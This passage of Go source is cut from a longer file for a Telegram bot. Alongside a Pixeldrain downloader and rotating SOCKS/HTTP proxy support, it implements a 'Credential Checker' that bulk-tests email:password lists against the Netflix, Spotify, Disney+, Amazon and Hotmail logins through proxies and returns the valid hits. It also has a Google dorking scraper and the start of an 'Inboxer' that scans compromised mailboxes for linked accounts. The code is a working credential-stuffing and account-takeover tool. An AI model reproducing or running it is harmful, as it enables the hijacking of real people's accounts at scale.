	if len(links) == 0 {
		return
	}
	
	sendText(bot, chatID, fmt.Sprintf("📥 Processing %d Pixeldrain link(s)...", len(links)))
	
	for i, link := range links {
		processPixeldrainLink(bot, chatID, link, i+1, len(links), userID)
	}
	
	sendText(bot, chatID, fmt.Sprintf("✅ Finished processing %d Pixeldrain link(s)!", len(links)))
}

func processPixeldrainLink(bot *tgbotapi.BotAPI, chatID int64, link PixeldrainLink, index int, total int, userID int64) {
	prefix := ""
	if total > 1 {
		prefix = fmt.Sprintf("[%d/%d] ", index, total)
	}
	
	msgObj := tgbotapi.NewMessage(chatID, fmt.Sprintf("%s⬇️ Downloading from Pixeldrain...\nFile ID: %s", prefix, link.FileID))
	sentMsg, _ := bot.Send(msgObj)
	
	// Create temp directory for this download
	tempDir, err := os.MkdirTemp(UploadsDir, "pixeldrain_")
	if err != nil {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s❌ Error creating temp dir: %v", prefix, err))
		return
	}
	defer os.RemoveAll(tempDir)
	
	// First get file info
	filename, fileSize, err := getPixeldrainFileInfo(link.FileID)
	if err != nil {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s❌ Failed to get file info: %v", prefix, err))
		return
	}
	
	editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s⬇️ Downloading: %s (%s)", prefix, filename, formatBytes(fileSize)))
	
	// Check file size before downloading
	if fileSize > 50*1024*1024 {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s❌ File too large for Telegram (max 50MB)\nSize: %s", prefix, formatBytes(fileSize)))
		return
	}
	
	// Download the file
	filePath, err := downloadPixeldrainFile(link.FileID, filename, tempDir)
	if err != nil {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s❌ Download failed: %v", prefix, err))
		return
	}
	
	editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s📤 Uploading: %s...", prefix, filename))
	
	// Upload to Telegram
	doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(filePath))
	doc.Caption = fmt.Sprintf("✅ %s\nSize: %s", filename, formatBytes(fileSize))
	_, err = bot.Send(doc)
	if err != nil {
		editText(bot, chatID, sentMsg.MessageID, fmt.Sprintf("%s❌ Upload failed: %v", prefix, err))
		return
	}
	
	// Delete the status message on success
	deleteMsg := tgbotapi.NewDeleteMessage(chatID, sentMsg.MessageID)
	bot.Request(deleteMsg)
}

func getPixeldrainFileInfo(fileID string) (string, int64, error) {
	infoURL := fmt.Sprintf("https://pixeldrain.com/api/file/%s/info", fileID)
	
	client := createProxyClient(60 * time.Second)
	req, err := http.NewRequest("GET", infoURL, nil)
	if err != nil {
		return "", 0, err
	}
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
	
	resp, err := client.Do(req)
	if err != nil {
		return "", 0, err
	}
	defer resp.Body.Close()
	
	if resp.StatusCode != 200 {
		return "", 0, fmt.Errorf("HTTP %d", resp.StatusCode)
	}
	
	var info struct {
		ID        string `json:"id"`
		Name      string `json:"name"`
		Size      int64  `json:"size"`
		MimeType  string `json:"mime_type"`
	}
	
	if err := json.NewDecoder(resp.Body).Decode(&info); err != nil {
		return "", 0, err
	}
	
	filename := info.Name
	if filename == "" {
		filename = fileID
	}
	
	return filename, info.Size, nil
}

func downloadPixeldrainFile(fileID string, filename string, destDir string) (string, error) {
	downloadURL := fmt.Sprintf("https://pixeldrain.com/api/file/%s?download", fileID)
	
	// Retry up to 3 times
	var lastErr error
	for attempt := 1; attempt <= 3; attempt++ {
		client := createProxyClient(15 * time.Minute) // Increased timeout
		req, err := http.NewRequest("GET", downloadURL, nil)
		if err != nil {
			return "", err
		}
		req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
		
		resp, err := client.Do(req)
		if err != nil {
			lastErr = fmt.Errorf("attempt %d: %v", attempt, err)
			log.Printf("Pixeldrain download attempt %d failed: %v", attempt, err)
			time.Sleep(time.Duration(attempt) * 2 * time.Second) // Backoff
			continue
		}
		
		if resp.StatusCode != 200 {
			resp.Body.Close()
			lastErr = fmt.Errorf("HTTP %d", resp.StatusCode)
			continue
		}
		
		filePath := filepath.Join(destDir, filename)
		file, err := os.Create(filePath)
		if err != nil {
			resp.Body.Close()
			return "", err
		}
		
		_, err = io.Copy(file, resp.Body)
		resp.Body.Close()
		file.Close()
		
		if err != nil {
			os.Remove(filePath)
			lastErr = fmt.Errorf("attempt %d write error: %v", attempt, err)
			continue
		}
		
		return filePath, nil
	}
	
	return "", lastErr
}

// ============ PROXY SUPPORT ============

const ProxyFile = "proxies.txt"

var proxyList []string
var proxyMutex sync.RWMutex
var currentProxyIndex int

func init() {
	loadProxies()
}

func loadProxies() {
	proxyMutex.Lock()
	defer proxyMutex.Unlock()
	
	proxyList = []string{}
	
	file, err := os.Open(ProxyFile)
	if err != nil {
		return
	}
	defer file.Close()
	
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" && !strings.HasPrefix(line, "#") {
			proxyList = append(proxyList, line)
		}
	}
	
	log.Printf("Loaded %d proxies", len(proxyList))
}

func getNextProxy() string {
	proxyMutex.RLock()
	defer proxyMutex.RUnlock()
	
	if len(proxyList) == 0 {
		return ""
	}
	
	proxy := proxyList[currentProxyIndex%len(proxyList)]
	currentProxyIndex++
	return proxy
}

func getProxyCount() int {
	proxyMutex.RLock()
	defer proxyMutex.RUnlock()
	return len(proxyList)
}

func handleProxyCommand(bot *tgbotapi.BotAPI, chatID int64, userID int64) {
	if !isOwner(userID) {
		sendText(bot, chatID, "❌ Owner only command")
		return
	}
	
	count := getProxyCount()
	msg := fmt.Sprintf(`🌐 *Proxy Settings*

Current proxies loaded: %d

Send a proxy file with proxies in format:
• `+"`host:port`"+`
• `+"`host:port:user:pass`"+`
• `+"`socks5://host:port`"+`
• `+"`socks5://user:pass@host:port`"+`

One proxy per line.`, count)
	
	sendMarkdown(bot, chatID, msg)
	userStates.Store(chatID, "waiting_proxy_file")
}

func handleProxyFileUpload(bot *tgbotapi.BotAPI, msg *tgbotapi.Message) {
	chatID := msg.Chat.ID
	
	if !isOwner(msg.From.ID) {
		sendText(bot, chatID, "❌ Owner only")
		return
	}
	
	document := msg.Document
	if document == nil {
		sendText(bot, chatID, "❌ No file received")
		return
	}
	
	// Download the file
	fileConfig := tgbotapi.FileConfig{FileID: document.FileID}
	file, err := bot.GetFile(fileConfig)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error getting file: %v", err))
		return
	}
	
	fileURL := file.Link(botToken)
	
	resp, err := http.Get(fileURL)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error downloading: %v", err))
		return
	}
	defer resp.Body.Close()
	
	// Save to proxy file
	outFile, err := os.Create(ProxyFile)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error creating file: %v", err))
		return
	}
	defer outFile.Close()
	
	_, err = io.Copy(outFile, resp.Body)
	if err != nil {
		sendText(bot, chatID, fmt.Sprintf("❌ Error saving: %v", err))
		return
	}
	
	// Reload proxies
	loadProxies()
	
	count := getProxyCount()
	sendText(bot, chatID, fmt.Sprintf("✅ Proxy file saved!\n\n📊 Loaded %d proxies", count))
}

// Create HTTP client with proxy support
func createProxyClient(timeout time.Duration) *http.Client {
	proxyStr := getNextProxy()
	
	if proxyStr == "" {
		return &http.Client{Timeout: timeout}
	}
	
	log.Printf("Using proxy: %s", proxyStr)
	
	// Parse proxy string - determine type
	var proxyAddr string
	var proxyUser, proxyPass string
	isSocks5 := false
	
	if strings.HasPrefix(proxyStr, "socks5://") {
		isSocks5 = true
		proxyStr = strings.TrimPrefix(proxyStr, "socks5://")
		// Check for user:pass@host:port
		if strings.Contains(proxyStr, "@") {
			parts := strings.SplitN(proxyStr, "@", 2)
			userPass := strings.SplitN(parts[0], ":", 2)
			proxyUser = userPass[0]
			if len(userPass) > 1 {
				proxyPass = userPass[1]
			}
			proxyAddr = parts[1]
		} else {
			proxyAddr = proxyStr
		}
	} else if strings.HasPrefix(proxyStr, "http://") || strings.HasPrefix(proxyStr, "https://") {
		// HTTP proxy
		proxyURL, err := url.Parse(proxyStr)
		if err != nil {
			log.Printf("Invalid proxy URL: %v", err)
			return &http.Client{Timeout: timeout}
		}
		transport := &http.Transport{
			Proxy: http.ProxyURL(proxyURL),
		}
		return &http.Client{Timeout: timeout, Transport: transport}
	} else {
		// Plain host:port format - assume SOCKS5 for port 1080, HTTP otherwise
		parts := strings.Split(proxyStr, ":")
		if len(parts) == 2 {
			proxyAddr = proxyStr
			if parts[1] == "1080" || parts[1] == "9050" || parts[1] == "9150" {
				isSocks5 = true
			}
		} else if len(parts) == 4 {
			// host:port:user:pass
			proxyAddr = parts[0] + ":" + parts[1]
			proxyUser = parts[2]
			proxyPass = parts[3]
			if parts[1] == "1080" || parts[1] == "9050" || parts[1] == "9150" {
				isSocks5 = true
			}
		} else {
			return &http.Client{Timeout: timeout}
		}
	}
	
	if isSocks5 {
		// SOCKS5 proxy
		var auth *proxy.Auth
		if proxyUser != "" {
			auth = &proxy.Auth{User: proxyUser, Password: proxyPass}
		}
		
		dialer, err := proxy.SOCKS5("tcp", proxyAddr, auth, proxy.Direct)
		if err != nil {
			log.Printf("Failed to create SOCKS5 dialer: %v", err)
			return &http.Client{Timeout: timeout}
		}
		
		transport := &http.Transport{
			DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
				return dialer.Dial(network, addr)
			},
		}
		
		return &http.Client{Timeout: timeout, Transport: transport}
	}
	
	// Default HTTP proxy
	proxyURL, _ := url.Parse("http://" + proxyAddr)
	transport := &http.Transport{
		Proxy: http.ProxyURL(proxyURL),
	}
	return &http.Client{Timeout: timeout, Transport: transport}
}


// ============== CHECKER MODULE ==============

func sendCheckerMenu(bot *tgbotapi.BotAPI, chatID int64) {
	msg := tgbotapi.NewMessage(chatID, "🔐 *Credential Checker*\n\nSelect service:")
	msg.ParseMode = "Markdown"
	keyboard := tgbotapi.NewInlineKeyboardMarkup(
		tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("📧 Hotmail/Outlook", "checker_hotmail"),
		),
		tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("📬 Inboxer", "inboxer_start"),
		),
		tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("❌ Cancel", "cancel_clean"),
		),
	)
	msg.ReplyMarkup = keyboard
	bot.Send(msg) // No auto-delete for checker menu
}

func stopChecker(bot *tgbotapi.BotAPI, chatID int64) {
	if sess, ok := checkerSessions.Load(chatID); ok {
		s := sess.(CheckerSession)
		s.Cancelled = true
		checkerSessions.Store(chatID, s)
		sendText(bot, chatID, "⏹ Checker stopped")
	} else {
		sendText(bot, chatID, "❌ No active checker session")
	}
}

func handleCheckerCallback(bot *tgbotapi.BotAPI, chatID int64, service string) {
	serviceName := map[string]string{
		"hotmail": "Hotmail/Outlook",
		"netflix": "Netflix",
		"spotify": "Spotify",
		"disney":  "Disney+",
		"amazon":  "Amazon Prime",
	}[service]
	
	msg := tgbotapi.NewMessage(chatID, fmt.Sprintf("🔐 *%s Checker*\n\nSend credentials file or paste them:\n`email:password`\n\nOne per line.", serviceName))
	msg.ParseMode = "Markdown"
	bot.Send(msg) // No auto-delete for checker prompt
	userStates.Store(chatID, "waiting_checker_"+service)
}

func handleCheckerInput(bot *tgbotapi.BotAPI, chatID int64, service string, input string) {
	lines := strings.Split(input, "\n")
	var creds []string
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line != "" && strings.Contains(line, ":") {
			creds = append(creds, line)
		}
	}
	
	if len(creds) == 0 {
		sendText(bot, chatID, "❌ No valid credentials found")
		return
	}
	
	session := CheckerSession{
		Service:     service,
		Credentials: creds,
		Running:     true,
	}
	checkerSessions.Store(chatID, session)
	
	go runChecker(bot, chatID, service, creds)
}

func handleCheckerFile(bot *tgbotapi.BotAPI, msg *tgbotapi.Message, service string) {
	chatID := msg.Chat.ID
	
	// Download file
	fileConfig := tgbotapi.FileConfig{FileID: msg.Document.FileID}
	file, err := bot.GetFile(fileConfig)
	if err != nil {
		sendText(bot, chatID, "❌ Failed to get file")
		return
	}
	
	fileURL := file.Link(bot.Token)
	resp, err := http.Get(fileURL)
	if err != nil {
		sendText(bot, chatID, "❌ Failed to download file")
		return
	}
	defer resp.Body.Close()
	
	body, _ := io.ReadAll(resp.Body)
	handleCheckerInput(bot, chatID, service, string(body))
}

func runChecker(bot *tgbotapi.BotAPI, chatID int64, service string, creds []string) {
	serviceName := map[string]string{
		"hotmail": "Hotmail/Outlook",
		"netflix": "Netflix",
		"spotify": "Spotify",
		"disney":  "Disney+",
		"amazon":  "Amazon Prime",
	}[service]
	
	initMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("🔐 *%s Checker*\n\n📊 Total: %d\n✅ Valid: 0\n❌ Invalid: 0\n⚠️ Errors: 0\n\n⏳ Starting...", serviceName, len(creds)))
	initMsg.ParseMode = "Markdown"
	keyboard := tgbotapi.NewInlineKeyboardMarkup(
		tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("❌ Cancel", "checker_cancel"),
		),
	)
	initMsg.ReplyMarkup = keyboard
	sentMsg, _ := bot.Send(initMsg)
	msgID := sentMsg.MessageID
	
	var results CheckerResults
	threads := 4
	sem := make(chan struct{}, threads)
	var wg sync.WaitGroup
	var mu sync.Mutex
	
	for i, cred := range creds {
		// Check if cancelled
		if sess, ok := checkerSessions.Load(chatID); ok {
			if sess.(CheckerSession).Cancelled {
				break
			}
		}
		
		wg.Add(1)
		sem <- struct{}{}
		
		go func(idx int, credential string) {
			defer wg.Done()
			defer func() { <-sem }()
			
			status := checkCredential(service, credential)
			
			mu.Lock()
			switch status {
			case "valid":
				results.Valid = append(results.Valid, credential)
			case "invalid":
				results.Invalid = append(results.Invalid, credential)
			case "custom":
				results.Custom = append(results.Custom, credential)
			default:
				results.Errors = append(results.Errors, credential)
			}
			
			// Update progress every 5 checks
			total := len(results.Valid) + len(results.Invalid) + len(results.Custom) + len(results.Errors)
			progress := float64(total) / float64(len(creds)) * 100
			
			if total%5 == 0 || total == len(creds) {
				progressBar := makeProgressBar(progress)
				updateText := fmt.Sprintf("🔐 *%s Checker*\n\n📊 Total: %d\n✅ Valid: %d\n❌ Invalid: %d\n⚠️ Errors: %d\n\n%s %.1f%%", 
					serviceName, len(creds), len(results.Valid), len(results.Invalid), len(results.Errors), progressBar, progress)
				editMsgMarkdownWithCancel(bot, chatID, msgID, updateText, "checker_cancel")
			}
			
			// Send intermediate results at 20%, 40%, 60%, 80%
			checkpoints := []int{20, 40, 60, 80}
			for _, cp := range checkpoints {
				expectedTotal := (len(creds) * cp) / 100
				if total == expectedTotal && len(results.Valid) > 0 {
					// Send intermediate file
					intermediateFile := fmt.Sprintf("/tmp/checker_%s_%d_%d.txt", service, time.Now().Unix(), cp)
					os.WriteFile(intermediateFile, []byte(strings.Join(results.Valid, "\n")), 0644)
					doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(intermediateFile))
					doc.Caption = fmt.Sprintf("📤 *%d%% Progress*\n✅ Valid so far: %d", cp, len(results.Valid))
					doc.ParseMode = "Markdown"
					bot.Send(doc)
					os.Remove(intermediateFile)
					break
				}
			}
			mu.Unlock()
		}(i, cred)
	}
	
	wg.Wait()
	
	// Delete progress message
	deleteMsg := tgbotapi.NewDeleteMessage(chatID, msgID)
	bot.Request(deleteMsg)
	
	// Send final results
	finalText := fmt.Sprintf("✅ *%s Checker Complete*\n\n📊 Total: %d\n✅ Valid: %d\n❌ Invalid: %d\n⚠️ Errors: %d", 
		serviceName, len(creds), len(results.Valid), len(results.Invalid), len(results.Errors))
	
	// Send valid results as file
	if len(results.Valid) > 0 {
		resultFile := fmt.Sprintf("/tmp/checker_%s_%d.txt", service, time.Now().Unix())
		os.WriteFile(resultFile, []byte(strings.Join(results.Valid, "\n")), 0644)
		
		doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(resultFile))
		doc.Caption = fmt.Sprintf("%s\n\n✅ Valid %s accounts: %d", finalText, serviceName, len(results.Valid))
		doc.ParseMode = "Markdown"
		bot.Send(doc)
		os.Remove(resultFile)
	} else {
		msg := tgbotapi.NewMessage(chatID, finalText)
		msg.ParseMode = "Markdown"
		sendTextAndDelete(bot, msg)
	}
	
	checkerSessions.Delete(chatID)
	userStates.Delete(chatID)
}

func checkCredential(service string, cred string) string {
	parts := strings.SplitN(cred, ":", 2)
	if len(parts) != 2 {
		return "error"
	}
	email := parts[0]
	password := parts[1]
	
	switch service {
	case "hotmail":
		return checkHotmail(email, password)
	case "netflix":
		return checkNetflix(email, password)
	case "spotify":
		return checkSpotify(email, password)
	case "disney":
		return checkDisney(email, password)
	case "amazon":
		return checkAmazon(email, password)
	default:
		return "error"
	}
}

func checkHotmail(email, password string) string {
	// Use Python checker script with OAuth2 flow
	cmd := exec.Command("venv/bin/python3",
		"hotmail_check.py", email, password)
	output, err := cmd.Output()
	if err != nil {
		return "error"
	}
	
	var result map[string]interface{}
	if err := json.Unmarshal(output, &result); err != nil {
		return "error"
	}
	
	status, _ := result["status"].(string)
	return status
}

func checkNetflix(email, password string) string {
	client := createProxyClient(15 * time.Second)
	
	// Netflix login check
	data := url.Values{}
	data.Set("userLoginId", email)
	data.Set("password", password)
	
	req, _ := http.NewRequest("POST", "https://www.netflix.com/login", strings.NewReader(data.Encode()))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
	
	resp, err := client.Do(req)
	if err != nil {
		return "error"
	}
	defer resp.Body.Close()
	
	body, _ := io.ReadAll(resp.Body)
	bodyStr := string(body)
	
	if strings.Contains(bodyStr, "profiles") || strings.Contains(bodyStr, "browse") {
		return "valid"
	}
	if strings.Contains(bodyStr, "incorrect") || strings.Contains(bodyStr, "password") {
		return "invalid"
	}
	return "error"
}

func checkSpotify(email, password string) string {
	client := createProxyClient(15 * time.Second)
	
	data := fmt.Sprintf(`{"username":"%s","password":"%s"}`, email, password)
	req, _ := http.NewRequest("POST", "https://accounts.spotify.com/api/login", strings.NewReader(data))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
	
	resp, err := client.Do(req)
	if err != nil {
		return "error"
	}
	defer resp.Body.Close()
	
	if resp.StatusCode == 200 {
		return "valid"
	}
	if resp.StatusCode == 401 || resp.StatusCode == 403 {
		return "invalid"
	}
	return "error"
}

func checkDisney(email, password string) string {
	client := createProxyClient(15 * time.Second)
	
	data := fmt.Sprintf(`{"email":"%s","password":"%s"}`, email, password)
	req, _ := http.NewRequest("POST", "https://global.edge.bamgrid.com/idp/login", strings.NewReader(data))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
	
	resp, err := client.Do(req)
	if err != nil {
		return "error"
	}
	defer resp.Body.Close()
	
	if resp.StatusCode == 200 {
		return "valid"
	}
	if resp.StatusCode == 401 || resp.StatusCode == 403 {
		return "invalid"
	}
	return "error"
}

func checkAmazon(email, password string) string {
	client := createProxyClient(15 * time.Second)
	
	data := url.Values{}
	data.Set("email", email)
	data.Set("password", password)
	
	req, _ := http.NewRequest("POST", "https://www.amazon.com/ap/signin", strings.NewReader(data.Encode()))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")
	
	resp, err := client.Do(req)
	if err != nil {
		return "error"
	}
	defer resp.Body.Close()
	
	body, _ := io.ReadAll(resp.Body)
	bodyStr := string(body)
	
	if strings.Contains(bodyStr, "nav-link-accountList") || strings.Contains(bodyStr, "Hello,") {
		return "valid"
	}
	if strings.Contains(bodyStr, "There was a problem") || strings.Contains(bodyStr, "incorrect") {
		return "invalid"
	}
	return "error"
}

// ============== DORK MODULE ==============

func handleDorkSearch(bot *tgbotapi.BotAPI, chatID int64, query string) {
	initMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("🔍 *Dorking...*\n\nQuery: `%s`\n\n⏳ Searching Google...", query))
	initMsg.ParseMode = "Markdown"
	sentMsg, _ := bot.Send(initMsg)
	msgID := sentMsg.MessageID
	
	// Use Google search via scraping
	results := googleDork(query, 50)
	
	if len(results) == 0 {
		editMsgMarkdown(bot, chatID, msgID, "❌ No results found for this dork query.")
		return
	}
	
	// Send results
	editMsgMarkdown(bot, chatID, msgID, fmt.Sprintf("✅ *Dork Complete*\n\nQuery: `%s`\nResults: %d", query, len(results)))
	
	// Save to file and send
	resultFile := fmt.Sprintf("/tmp/dork_%d.txt", time.Now().Unix())
	os.WriteFile(resultFile, []byte(strings.Join(results, "\n")), 0644)
	
	doc := tgbotapi.NewDocument(chatID, tgbotapi.FilePath(resultFile))
	doc.Caption = fmt.Sprintf("🔍 Dork results: %d URLs", len(results))
	bot.Send(doc)
	
	os.Remove(resultFile)
}

func googleDork(query string, maxResults int) []string {
	var results []string
	
	// Use DuckDuckGo HTML as backup (Google blocks scraping)
	encodedQuery := url.QueryEscape(query)
	
	for start := 0; start < maxResults; start += 10 {
		// Try Google first
		cmd := exec.Command("curl", "-s", "-m", "10",
			"-H", "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
			fmt.Sprintf("https://www.google.com/search?q=%s&start=%d&num=10", encodedQuery, start))
		
		output, err := cmd.Output()
		if err != nil {
			continue
		}
		
		// Extract URLs from Google results
		urlPattern := regexp.MustCompile(`<a href="/url\?q=([^&"]+)&`)
		matches := urlPattern.FindAllStringSubmatch(string(output), -1)
		
		for _, match := range matches {
			if len(match) > 1 {
				decodedURL, _ := url.QueryUnescape(match[1])
				if !strings.Contains(decodedURL, "google.com") && 
				   !strings.Contains(decodedURL, "youtube.com") &&
				   strings.HasPrefix(decodedURL, "http") {
					results = append(results, decodedURL)
				}
			}
		}
		
		// Also try extracting from data-href
		dataPattern := regexp.MustCompile(`data-href="(https?://[^"]+)"`)
		dataMatches := dataPattern.FindAllStringSubmatch(string(output), -1)
		for _, match := range dataMatches {
			if len(match) > 1 && !strings.Contains(match[1], "google.com") {
				results = append(results, match[1])
			}
		}
		
		if len(results) >= maxResults {
			break
		}
		
		time.Sleep(500 * time.Millisecond) // Rate limiting
	}
	
	// Deduplicate
	seen := make(map[string]bool)
	var unique []string
	for _, r := range results {
		if !seen[r] {
			seen[r] = true
			unique = append(unique, r)
		}
	}
	
	return unique
}

// ============== DEFAULT DOMAINS MODULE ==============

func init() {
	loadDefaultDomains()
}

func loadDefaultDomains() {
	data, err := os.ReadFile(defaultDomainsFile)
	if err != nil {
		// File doesn't exist, save defaults
		saveDefaultDomains()
		return
	}
	
	lines := strings.Split(string(data), "\n")
	var domains []string
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line != "" {
			domains = append(domains, line)
		}
	}
	if len(domains) > 0 {
		defaultDomains = domains
	}
}

func saveDefaultDomains() {
	data := strings.Join(defaultDomains, "\n")
	os.WriteFile(defaultDomainsFile, []byte(data), 0644)
}

func showDefaultMenu(bot *tgbotapi.BotAPI, chatID int64) {
	msg := tgbotapi.NewMessage(chatID, "🎯 *Default Domains Menu*\n\nSelect an option:")
	msg.ParseMode = "Markdown"
	keyboard := tgbotapi.NewInlineKeyboardMarkup(
		tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("🔍 Search Default", "default_search"),
		),
		tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("📝 Edit Default", "default_edit"),
		),
		tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("➕ Add to Default", "default_add"),
		),
		tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("➖ Delete from Default", "default_del"),
		),
		tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("❌ Cancel", "cancel_clean"),
		),
	)
	msg.ReplyMarkup = keyboard
	sendTextAndDelete(bot, msg)
}

func showDefaultDomains(bot *tgbotapi.BotAPI, chatID int64) {
	msg := "🎯 *Default Domains:*\n\n"
	for i, domain := range defaultDomains {
		msg += fmt.Sprintf("%d. `%s`\n", i+1, domain)
	}
	msg += fmt.Sprintf("\n📊 *Total:* %d domains", len(defaultDomains))
	sendMarkdown(bot, chatID, msg)
}

func showDeleteDomainMenu(bot *tgbotapi.BotAPI, chatID int64) {
	if len(defaultDomains) == 0 {
		sendText(bot, chatID, "❌ No domains to delete")
		return
	}
	
	msg := tgbotapi.NewMessage(chatID, "➖ *Delete Domain*\n\nSelect domain to remove:")
	msg.ParseMode = "Markdown"
	
	var rows [][]tgbotapi.InlineKeyboardButton
	for _, domain := range defaultDomains {
		rows = append(rows, tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("❌ "+domain, "deldomain_"+domain),
		))
	}
	rows = append(rows, tgbotapi.NewInlineKeyboardRow(
		tgbotapi.NewInlineKeyboardButtonData("⬅️ Back", "cancel_clean"),
	))
	
	keyboard := tgbotapi.NewInlineKeyboardMarkup(rows...)
	msg.ReplyMarkup = keyboard
	sendTextAndDelete(bot, msg)
}

func addDefaultDomain(bot *tgbotapi.BotAPI, chatID int64, domain string) {
	// Check if already exists
	for _, d := range defaultDomains {
		if strings.EqualFold(d, domain) {
			sendText(bot, chatID, "❌ Domain already exists")
			return
		}
	}
	
	defaultDomains = append(defaultDomains, domain)
	saveDefaultDomains()
	sendMarkdown(bot, chatID, fmt.Sprintf("✅ Added `%s` to default domains", domain))
}

func deleteDefaultDomain(bot *tgbotapi.BotAPI, chatID int64, domain string) {
	var newDomains []string
	found := false
	for _, d := range defaultDomains {
		if strings.EqualFold(d, domain) {
			found = true
		} else {
			newDomains = append(newDomains, d)
		}
	}
	
	if !found {
		sendText(bot, chatID, "❌ Domain not found")
		return
	}
	
	defaultDomains = newDomains
	saveDefaultDomains()
	sendMarkdown(bot, chatID, fmt.Sprintf("✅ Removed `%s` from default domains", domain))
}

func searchDefaultDomains(bot *tgbotapi.BotAPI, chatID int64, userID int64) {
	if len(defaultDomains) == 0 {
		sendText(bot, chatID, "❌ No default domains configured")
		return
	}
	
	domainList := strings.Join(defaultDomains, ", ")
	initMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("🎯 *Searching Default Domains*\n\n📊 Domains: %d\n%s\n\n⏳ Starting...", len(defaultDomains), domainList))
	initMsg.ParseMode = "Markdown"
	sentMsg, _ := bot.Send(initMsg)
	msgID := sentMsg.MessageID
	
	// Search all domains
	query := strings.Join(defaultDomains, ",")
	
	// Update message
	editMsgMarkdown(bot, chatID, msgID, fmt.Sprintf("🎯 *Searching Default Domains*\n\n📊 Domains: %d\n\n🔍 Searching...", len(defaultDomains)))
	
	// Use existing multi-domain search
	go searchMultipleDomains(bot, chatID, query, userID)
}

// ============== INBOXER MODULE ==============

func handleInboxerCallback(bot *tgbotapi.BotAPI, chatID int64) {
	msg := tgbotapi.NewMessage(chatID, "📬 *Inboxer - Inbox Scanner*\n\nSend credentials to scan inbox for services:\n`email:password`\n\nOne per line.\n\n_Detects: Facebook, Twitter, LinkedIn, Google, PayPal, Netflix, Spotify, Amazon, Steam, PlayStation, Discord, etc._")
	msg.ParseMode = "Markdown"
	sendTextAndDelete(bot, msg)
	userStates.Store(chatID, "waiting_inboxer")
}

func handleInboxerInput(bot *tgbotapi.BotAPI, chatID int64, input string) {
	lines := strings.Split(input, "\n")
	var creds []string
	for _, line := range lines {
		line = strings.TrimSpace(line)
		if line != "" && strings.Contains(line, ":") {
			creds = append(creds, line)
		}
	}
	
	if len(creds) == 0 {
		sendText(bot, chatID, "❌ No valid credentials found")
		return
	}
	
	go runInboxer(bot, chatID, creds)
}

func handleInboxerFile(bot *tgbotapi.BotAPI, msg *tgbotapi.Message) {
	chatID := msg.Chat.ID
	
	// Download file
	fileConfig := tgbotapi.FileConfig{FileID: msg.Document.FileID}
	file, err := bot.GetFile(fileConfig)
	if err != nil {
		sendText(bot, chatID, "❌ Failed to get file")
		return
	}
	
	fileURL := file.Link(bot.Token)
	resp, err := http.Get(fileURL)
	if err != nil {
		sendText(bot, chatID, "❌ Failed to download file")
		return
	}
	defer resp.Body.Close()
	
	body, _ := io.ReadAll(resp.Body)
	handleInboxerInput(bot, chatID, string(body))
}

func runInboxer(bot *tgbotapi.BotAPI, chatID int64, creds []string) {
	// Store session
	inboxerSessions.Store(chatID, InboxerSession{Running: true, Cancelled: false})
	
	initMsg := tgbotapi.NewMessage(chatID, fmt.Sprintf("📬 *Inboxer*\n\n📊 Total: %d\n✅ Hits: 0\n❌ Bad: 0\n⚠️ Errors: 0\n\n⏳ Starting...", len(creds)))
	initMsg.ParseMode = "Markdown"
	keyboard := tgbotapi.NewInlineKeyboardMarkup(
		tgbotapi.NewInlineKeyboardRow(
			tgbotapi.NewInlineKeyboardButtonData("❌ Cancel", "inboxer_cancel"),
		),
	)
	initMsg.ReplyMarkup = keyboard
	sentMsg, _ := bot.Send(initMsg)
	msgID := sentMsg.MessageID
	
	var hits []string
	var badCount, errorCount int
	var mu sync.Mutex
	var wg sync.WaitGroup
	cancelled := false
	
	sem := make(chan struct{}, 3) // 3 concurrent
	
	for i, cred := range creds {
		// Check if cancelled
